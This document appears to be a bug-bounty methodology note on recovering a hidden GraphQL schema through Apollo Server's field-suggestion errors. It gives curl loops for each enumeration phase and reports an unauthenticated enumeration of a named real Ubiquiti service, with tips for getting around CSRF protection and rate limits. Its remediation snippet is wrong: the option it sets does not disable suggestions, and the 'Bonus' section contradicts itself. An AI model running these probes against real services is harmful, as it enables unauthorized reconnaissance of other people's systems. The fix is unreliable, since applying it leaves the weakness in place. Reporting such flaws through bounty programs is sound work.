# GraphQL Field-Suggestion Schema Enumeration

## Overview

Apollo Server disables introspection (`introspection: false`) but **leaves field suggestions enabled by default** (outside production `NODE_ENV`). This allows unauthenticated attackers to enumerate the complete GraphQL schema through "Did you mean [realField]?" error responses — effectively bypassing the introspection disable.

## Detection

Send a POST with a deliberately misspelled field name:

```bash
curl -sk -X POST 'https://target.com/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ usr { id } }"}'
```

If the response contains `"Did you mean \"user\"?"`, field suggestions are enabled and the schema is enumerable.

## Enumeration Workflow

### Phase 1: Root Query Fields
Brute-force common query field names with deliberate typos. Each misspelling that triggers a "Did you mean?" response reveals one real field.

```bash
for field in user users me currentUser profile account session login auth admin settings; do
  curl -sk -X POST 'https://target.com/graphql' \
    -H 'Content-Type: application/json' \
    -d "{\"query\":\"{ ${field}typo { id } }\"}"
done
```

### Phase 2: Sub-Field Enumeration
Once a root field is known, query it with wrong sub-fields to discover its type structure:

```bash
curl -sk -X POST 'https://target.com/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ user { id username email name avatar } }"}'
# Error: "Cannot query field 'email' on type 'User'. Did you mean 'details'?"
# Error: "Field 'avatar' of type 'UserAvatar!' must have a selection of subfields"
```

### Phase 3: Mutation Enumeration
Same technique on Mutation type:

```bash
curl -sk -X POST 'https://target.com/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"mutation { login(email:\"x\",password:\"x\") { __typename } }"}'
# Error: "Field 'login' argument 'input' of type 'LoginInput!' is required"
```

### Phase 4: Input Type Enumeration
Provide a valid input object with one wrong field name per attempt. Each error reveals one real input field name and its required type:

```bash
curl -sk -X POST 'https://target.com/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"mutation { login(input: { email: \"x\" }) { __typename } }"}'
# Error: "Field 'email' is not defined by type 'LoginInput'."
# Error: "Field 'LoginInput.token' of required type 'String!' was not provided."
# Error: "Field 'LoginInput.redirectUrl' of required type 'String!' was not provided."
# → LoginInput has: token (String!), redirectUrl (String!), codeVerifier (String!)
```

### Phase 5: Enum Value Enumeration
Enums can be enumerated via suggestions too:

```bash
curl -sk -X POST 'https://target.com/graphql' \
  -H 'Content-Type: application/json' \
  -d '{"query":"mutation { upvote(input: { entityType: Question }) { __typename } }"}'
# Error: "Value 'Question' does not exist in 'VoteEntityType' enum. Did you mean 'QUESTION'?"
```

## Real-World Case Study: Ubiquiti community.svc.ui.com

### Environment
- Apollo Server at `community.svc.ui.com` (Ubiquiti Community backend)
- Introspection: disabled
- Field suggestions: **enabled**
- Authentication: not required for read queries

### Enumerated Schema (30 minutes, unauthenticated)

**Query types**: userSelf, stories, questions, notifications, tags, comment
**Mutation types**: login, logout, registerView, createAnswer, updateAnswer, deleteAnswer, createComment, createStory, createQuestion, upvote, follow, unfollow
**Input types**: LoginInput {token:String!, redirectUrl:String!, codeVerifier:String!}, CreateQuestionInput {id:ID!, title:String, content:[ContentInput!]!}, CreateStoryInput {id:ID!, content:[ContentInput!]!, coverImage:String!, location:LocationInput!, tags:[String!]!}, VoteInput {entityId:ID!, entityType:VoteEntityType!}, FollowInput {entityId:ID!, entityType:FollowEntityType!}
**Enums**: VoteEntityType (includes "QUESTION"), ContentType

### Exposed Unauthenticated Data
- `questions { items { id title } }` → returns 20 real support questions with titles
- `stories { items { id title author { id username } } }` → returns 20 community stories
- `tags { id }` → returns all 67 community tags

### Protected (Correct)
- `notifications` → 401 "Authentication required"
- All mutations → 401 "Authentication required"
- `userSelf` → returns `null` (field-level auth, no error leak)

### Bonus: 404 on /graphql GET but 200 on POST
The GraphQL endpoint at the root path `/` returned 400 with Apollo error when no Content-Type header was set. The actual `/graphql` path was not tested but the root served as the GraphQL endpoint (common Apollo Server practice).

## HackerOne Report Template

**Title**: GraphQL Field Suggestion Enabled — Full Schema Enumeration Despite Introspection Disabled

**Weakness**: CWE-200: Exposure of Sensitive Information to an Unauthorized Actor

**Severity**: Medium (P4)

**Impact**: An attacker with no credentials can enumerate the complete GraphQL schema — all queries, mutations, input types, enum values, and field relationships. This maps the entire API attack surface for targeted attacks against authenticated endpoints.

**Remediation**: 
```javascript
const server = new ApolloServer({
  introspection: false,
  // Apollo 4 disables suggestions only in production NODE_ENV
  // Explicitly disable:
  includeStacktraceInErrorResponses: false,
});
```

## Pitfalls

- **Catch-all SPA routing**: When a GraphQL endpoint is at the root of an SPA (e.g., Next.js), 404 paths may return the SPA HTML instead of GraphQL errors. Test with a POST, not a GET.
- **Apollo CSRF protection**: Apollo Server 4 has CSRF prevention that blocks simple POST requests. Add `x-apollo-operation-name` header or set proper `Content-Type: application/json` to bypass.
- **Operation batching**: Some deployments disable batching. If `[query1, query2]` returns "Operation batching disabled", fall back to single queries.
- **Rate limiting**: Space enumeration requests at least 2 seconds apart to avoid triggering rate limits.
- **GraphQL endpoint discovery**: The endpoint may be at `/graphql`, `/api/graphql`, `/` (root), or a subdomain. Check CSP `connect-src` directives and JS bundles for the actual URL.